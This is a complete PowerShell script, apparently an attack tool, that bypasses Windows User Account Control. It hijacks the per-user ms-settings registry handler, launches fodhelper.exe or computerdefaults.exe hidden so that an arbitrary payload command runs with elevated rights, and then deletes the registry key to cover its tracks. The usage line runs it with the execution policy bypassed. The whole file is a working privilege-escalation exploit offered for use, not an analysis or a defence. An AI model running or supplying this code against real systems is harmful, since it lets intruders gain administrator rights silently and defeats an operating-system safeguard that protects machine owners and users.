# bypass.ps1 - PowerShell UAC bypass (fodhelper + computerdefaults fallback)
# Usage: powershell -ep bypass -f bypass.ps1 "whoami /priv"
param([Parameter(Position=0)][string]$Payload = "cmd.exe /k whoami /groups")

$ErrorActionPreference = 'Stop'

function Test-Elevated {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object Security.Principal.WindowsPrincipal($id)).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

if (Test-Elevated) {
    Write-Host "[+] already elevated"
    Start-Process cmd.exe -ArgumentList "/c $Payload"
    return
}

$key = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
$cmd = "$env:windir\System32\cmd.exe /c $Payload"

try {
    New-Item -Path $key -Force | Out-Null
    # remove DelegateExecute so the hijack fires directly
    Remove-ItemProperty -Path $key -Name 'DelegateExecute' -ErrorAction SilentlyContinue
    Set-ItemProperty -Path $key -Name '(default)' -Value $cmd -Force

    foreach ($launcher in @('fodhelper.exe','computerdefaults.exe')) {
        $path = Join-Path $env:windir "System32\$launcher"
        if (-not (Test-Path $path)) { continue }
        Start-Process -FilePath $path -ArgumentList 'ms-settings:' -WindowStyle Hidden
        Start-Sleep -Milliseconds 1500
        Write-Host "[+] spawned $launcher"
        break
    }
}
finally {
    Start-Sleep -Milliseconds 2500
    Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -ErrorAction SilentlyContinue
    Write-Host "[*] registry hijack removed"
}
